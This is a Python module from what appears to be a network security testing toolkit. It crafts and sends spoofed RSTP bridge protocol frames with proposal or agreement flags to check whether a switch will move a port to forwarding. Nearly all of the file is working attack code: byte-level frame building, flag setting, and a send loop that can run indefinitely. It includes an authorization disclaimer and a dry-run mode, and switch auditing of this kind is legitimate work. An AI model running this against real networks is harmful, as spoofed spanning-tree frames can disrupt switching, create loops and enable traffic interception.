"""RSTP proposal and agreement abuse: send RST BPDUs that carry a proposal or an agreement.

RSTP (IEEE 802.1w) speeds up convergence with a handshake. A designated port sends a proposal
to its neighbour. The neighbour, once it has agreed the topology, answers with an agreement,
and both ports move to forwarding without waiting for the timers. The handshake is not
authenticated: a BPDU with the right flags is accepted as if it came from a bridge in the
topology.

This module sends RST BPDUs from the operator's port, with the role flags, proposal flag or
agreement flag the operator chooses. The audit records whether the switch under test moves
the port to forwarding after the frame. The module does not decide whether that is a finding.

The frame layout follows IEEE 802.1w, section 9.3 (RST BPDU, version 2, type 0x02).

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, Raw, sendp
from scapy.packet import Packet

from macabre.attacks.bpdu_spoofing import (
    DEFAULT_PORT_ID,
    FORWARD_DELAY,
    HELLO_TIME,
    LLC_STP,
    MAX_AGE,
    MAX_PORT_ID,
    STP_MAC,
    validate_priority,
)
from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

RSTP_VERSION = 2
RST_BPDU_TYPE = 0x02
FLAG_PROPOSAL = 0x02
FLAG_ROLE_DESIGNATED = 0x0C   # port role bits 2-3 = 3 (designated)
FLAG_LEARNING = 0x10
FLAG_FORWARDING = 0x20
FLAG_AGREEMENT = 0x40
MODES = ("proposal", "agreement")
MIN_INTERVAL = 0.5  # seconds; RSTP hello time is 2 s, a faster run is a flood, not a handshake


@dataclass(frozen=True)
class RstpProposalAgreementConfig:
    iface: str                          # attacker interface, on the switch port under test
    mode: str = "proposal"              # "proposal" or "agreement"
    root_priority: int = 0              # priority of the root bridge advertised
    root_mac: str = ""                  # root bridge MAC; empty = this interface's MAC
    bridge_priority: int = 0            # priority of the sending bridge ID
    port_id: int = DEFAULT_PORT_ID      # port identifier carried in the BPDU
    count: int = 0                      # BPDUs to send; 0 = run until stopped
    interval: float = 2.0               # seconds between BPDUs (the RSTP hello time)
    dry_run: bool = False               # build BPDUs but do not send them

    def __post_init__(self) -> None:
        if self.mode not in MODES:
            raise ValueError("Mode must be 'proposal' or 'agreement'.")
        validate_priority(self.root_priority, "Root priority")
        validate_priority(self.bridge_priority, "Bridge priority")
        if self.root_mac:
            normalize_unicast_mac(self.root_mac)
        if not 0 <= self.port_id <= MAX_PORT_ID:
            raise ValueError("Port ID must fit in 16 bits.")
        if self.count < 0:
            raise ValueError("Count cannot be negative.")
        if self.interval < MIN_INTERVAL:
            raise ValueError(f"Interval must be at least {MIN_INTERVAL} s.")


@dataclass
class RstpProposalAgreementStats:
    sender_mac: str = ""
    frames: int = 0
    status: str = ""


def rst_flags(mode: str) -> int:
    """Flags for a designated port sending a proposal or an agreement."""
    if mode == "proposal":
        return FLAG_ROLE_DESIGNATED | FLAG_PROPOSAL | FLAG_LEARNING
    if mode == "agreement":
        return FLAG_ROLE_DESIGNATED | FLAG_AGREEMENT | FLAG_LEARNING | FLAG_FORWARDING
    raise ValueError("Mode must be 'proposal' or 'agreement'.")


def _bridge_id(priority: int, mac: str) -> bytes:
    return struct.pack("!H", priority) + bytes.fromhex(normalize_unicast_mac(mac).replace(":", ""))


def rst_body(
    mode: str,
    root_priority: int,
    root_mac: str,
    bridge_priority: int,
    bridge_mac: str,
    port_id: int = DEFAULT_PORT_ID,
) -> bytes:
    """The 36-byte RST BPDU that follows the LLC header (35 bytes of config plus version 1 length 0)."""
    return (
        struct.pack("!HBBB", 0, RSTP_VERSION, RST_BPDU_TYPE, rst_flags(mode))
        + _bridge_id(root_priority, root_mac)
        + struct.pack("!I", 0)                          # root path cost
        + _bridge_id(bridge_priority, bridge_mac)
        + struct.pack("!H", port_id)
        + struct.pack("!HHHH", 0, MAX_AGE, HELLO_TIME, FORWARD_DELAY)
        + struct.pack("!B", 0)                          # version 1 length
    )


def build_rstp_frame(
    sender_mac: str,
    mode: str,
    root_priority: int = 0,
    root_mac: str = "",
    bridge_priority: int = 0,
    port_id: int = DEFAULT_PORT_ID,
) -> Packet:
    """RST BPDU from `sender_mac` to the STP group address, with an 802.3 length field."""
    sender = normalize_unicast_mac(sender_mac)
    body = rst_body(mode, root_priority, root_mac or sender, bridge_priority, sender, port_id)
    payload = LLC_STP + body
    return Ether(src=sender, dst=STP_MAC, type=len(payload)) / Raw(payload)


def run_rstp_proposal_agreement(
    config: RstpProposalAgreementConfig,
    stop_event: threading.Event,
    on_progress: Callable[[RstpProposalAgreementStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> RstpProposalAgreementStats:
    """Send RST BPDUs in the chosen mode until `count` or `stop_event`."""
    run = run or run_command
    send = send or sendp

    if config.dry_run:
        stats = RstpProposalAgreementStats(
            status=f"Dry run: would send RST BPDUs with a {config.mode} to {STP_MAC}. Nothing sent.",
        )
        on_progress(replace(stats))
        return stats

    sender_mac = read_interface_mac(config.iface, run)
    root_mac = normalize_unicast_mac(config.root_mac) if config.root_mac else sender_mac
    stats = RstpProposalAgreementStats(sender_mac=sender_mac)
    while not stop_event.is_set() and (config.count == 0 or stats.frames < config.count):
        frame = build_rstp_frame(
            sender_mac,
            config.mode,
            root_priority=config.root_priority,
            root_mac=root_mac,
            bridge_priority=config.bridge_priority,
            port_id=config.port_id,
        )
        send(frame, iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    return stats
